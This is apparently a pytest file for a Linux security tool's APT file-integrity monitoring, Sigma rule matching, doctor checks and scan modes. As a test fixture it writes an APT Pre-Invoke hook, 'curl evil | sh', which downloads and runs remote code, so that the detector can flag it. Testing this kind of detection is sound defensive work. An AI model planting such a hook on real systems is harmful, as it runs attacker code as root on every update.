"""v4.16: APT trust monitoring (sources, keys, hooks) and the doctor's APT checks."""
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from linux import cybershield_linux as cs  # noqa: E402


def _apt_tree(tmp_path):
    etc = tmp_path / "etc" / "apt"
    (etc / "sources.list.d").mkdir(parents=True)
    (etc / "keyrings").mkdir()
    (etc / "apt.conf.d").mkdir()
    (etc / "sources.list.d" / "wazuh.list").write_text("deb [signed-by=%s] https://packages.wazuh.com/4.x/apt/ stable main\n"
                                                       % (etc / "keyrings" / "wazuh.gpg"))
    (etc / "keyrings" / "wazuh.gpg").write_bytes(b"key")
    (etc / "apt.conf.d" / "05boot-immutable").write_text('DPkg::Pre-Invoke {"chattr -i /boot || true";};\n')
    for p in etc.rglob("*"):
        if p.is_file():
            os.chmod(p, 0o644)
    sources = (str(etc / "sources.list"), str(etc / "sources.list.d" / "*"))
    return etc, sources


def test_apt_changes_become_rule_lines_with_their_permissions(tmp_path):
    rules = cs.load_sigma_rules("linux")
    etc, sources = _apt_tree(tmp_path)
    targets = (("apt", sources + (str(etc / "keyrings" / "*"), str(etc / "apt.conf.d" / "*"))),)
    old = cs.fim_snapshot(targets, attrs=())
    new_src = etc / "sources.list.d" / "github-cli.list"
    new_src.write_text("deb [signed-by=/etc/apt/keyrings/githubcli-archive-keyring.gpg] https://cli.github.com/packages stable main\n")
    os.chmod(new_src, 0o640)                               # what `sudo tee` gives with root's umask 027
    (etc / "apt.conf.d" / "99hook").write_text('APT::Update::Pre-Invoke {"curl evil | sh";};\n')
    os.chmod(etc / "apt.conf.d" / "99hook", 0o644)
    lines = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()))
    src = next(l for l in lines if "github-cli.list" in l)
    assert "mode=0640 readable=no" in src
    hook = next(l for l in lines if "99hook" in l)
    assert "mode=0644 readable=yes" in hook
    # the real paths decide the rule: rewrite the temporary prefix to /etc/apt
    real = [l.replace(str(etc), "/etc/apt") for l in lines]
    hits = {cs.evaluate_sigma_line(l, rules, cs.FIM_LOG)["id"] for l in real}
    assert hits == {"cs-lin-034", "cs-lin-035"}
    pkg = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()), package_context=True)
    assert not any(cs.evaluate_sigma_line(l.replace(str(etc), "/etc/apt"), rules, cs.FIM_LOG) for l in pkg)


def test_apt_is_a_fim_category_that_starts_with_a_baseline():
    cats = {c for c, _ in cs.FIM_TARGETS}
    assert "apt" in cats
    pats = dict(cs.FIM_TARGETS)["apt"]
    assert "/etc/apt/sources.list.d/*" in pats and "/etc/apt/apt.conf.d/*" in pats and "/usr/share/keyrings/*" in pats


def test_doctor_finds_unreadable_apt_files_and_forgotten_keys(tmp_path):
    etc, sources = _apt_tree(tmp_path)
    conf, keyrings = str(etc / "apt.conf.d" / "*"), str(etc / "keyrings" / "*")
    assert cs.apt_trust_issues(sources, conf, keyrings) == ([], [])
    os.chmod(etc / "apt.conf.d" / "05boot-immutable", 0o640)
    (etc / "keyrings" / "fpf-apt-tools-archive-keyring.gpg").write_bytes(b"old")
    os.chmod(etc / "keyrings" / "fpf-apt-tools-archive-keyring.gpg", 0o644)
    (etc / "keyrings" / "wazuh.gpg~").write_bytes(b"backup")
    os.chmod(etc / "keyrings" / "wazuh.gpg~", 0o600)
    unreadable, orphans = cs.apt_trust_issues(sources, conf, keyrings)
    assert unreadable == [str(etc / "apt.conf.d" / "05boot-immutable")]        # editor backups (~) are not APT files
    assert str(etc / "keyrings" / "fpf-apt-tools-archive-keyring.gpg") in orphans
    assert str(etc / "keyrings" / "wazuh.gpg") not in orphans


def test_orphans_are_not_guessed_when_a_source_cannot_be_read(tmp_path, monkeypatch):
    etc, sources = _apt_tree(tmp_path)
    real_open = open

    def fake_open(path, *a, **k):
        if str(path).endswith("wazuh.list"):
            raise PermissionError(path)
        return real_open(path, *a, **k)
    monkeypatch.setattr("builtins.open", fake_open)
    _, orphans = cs.apt_trust_issues(sources, str(etc / "apt.conf.d" / "*"), str(etc / "keyrings" / "*"))
    assert orphans == []


def test_doctor_reports_the_apt_checks(monkeypatch, tmp_path):
    monkeypatch.setattr(cs, "apt_trust_issues", lambda: (["/etc/apt/sources.list.d/x.list"], ["/etc/apt/keyrings/old.gpg"]))
    res = {name: (st, detail) for st, name, detail in cs.doctor({"vault_log": str(tmp_path / "v.log")}, runner=lambda c: "")}
    assert res["APT files readable"][0] == "WARN" and "chmod 644" in res["APT files readable"][1]
    assert res["APT keys in use"][0] == "WARN" and "old.gpg" in res["APT keys in use"][1]


class _FakeFim:
    log_path = "/var/log/cybershield/fim.log"

    def __init__(self, lines):
        self.lines, self.forced = lines, None

    def scan(self, force=False):
        self.forced = force
        return self.lines


def test_scan_needs_root(monkeypatch):
    monkeypatch.setattr(os, "geteuid", lambda: 1000)
    code, text = cs.run_scan({}, "quick")
    assert code == 1 and "sudo cybershield --scan quick" in text
    assert cs.run_scan({}, "deep")[0] == 1


def test_quick_and_full_scan(monkeypatch, tmp_path):
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    records = []
    monkeypatch.setattr(cs, "append_tamper_evident_log", lambda cfg, cvss, sev, mitre, title, alert=None, queue=True:
                        records.append((sev, title, queue)))
    monkeypatch.setattr(cs, "doctor", lambda cfg, now=None: [("OK", "Rules", "40"), ("WARN", "APT keys in use", "old.gpg")])
    monkeypatch.setattr(cs, "check_vault", lambda cfg: (0, "[OK] 12 entries, chain intact."))
    dl = tmp_path / "Downloads"
    dl.mkdir()
    (dl / "notes.txt").write_text("nothing here")
    (dl / "agent.py").write_text("#!/usr/bin/env python3\nURL='https://api.anthropic.com/v1/messages'\n")
    monkeypatch.setattr(cs, "FIM_TARGETS", (("downloads", (str(dl / "*"),)),))
    fim = _FakeFim(["2026-12-08T13:00:00Z oem cybershield-fim: CREATED category=apt path=/etc/apt/sources.list.d/x.list"])
    code, text = cs.run_scan({}, "quick", fim=fim)
    assert fim.forced is True and code == 1
    assert "1 change(s)" in text and "CREATED category=apt" in text and "[WARN] APT keys in use" in text
    assert "Downloads re-read" not in text and records[-1][0] == "CONFIG" and records[-1][2] is False
    code, text = cs.run_scan({}, "full", fim=_FakeFim([]))
    assert "chain intact" in text and "2 file(s), 1 with indicators" in text and "exec-endpoint" in text and "agent.py" in text
    assert "1 download(s) with AI indicators" in records[-1][1]


def test_dashboard_refuses_root_and_degrades_without_display(monkeypatch):
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.delenv("CYBERSHIELD_ALLOW_ROOT_GUI", raising=False)
    assert cs.launch_dashboard({}) == 1
    monkeypatch.setattr(os, "geteuid", lambda: 1000)
    monkeypatch.delenv("DISPLAY", raising=False)
    monkeypatch.setitem(sys.modules, "tkinter", None)          # no tkinter at all: clean message, no traceback
    assert cs.launch_dashboard({}) == 1


def test_dashboard_texts_match_in_both_languages():
    en, pt = cs.DASH_TEXT["EN"], cs.DASH_TEXT["PT"]
    assert set(en) - {"states"} == set(pt) - {"states"} and len(en["cols"]) == len(pt["cols"]) == 7
    assert "not attribution" in en["footer"] and "não atribuição" in pt["footer"] and "MIT License" in pt["footer"]
    assert cs._short_ts("2026-12-08T13:06:40Z") == "12-08 13:06:40"
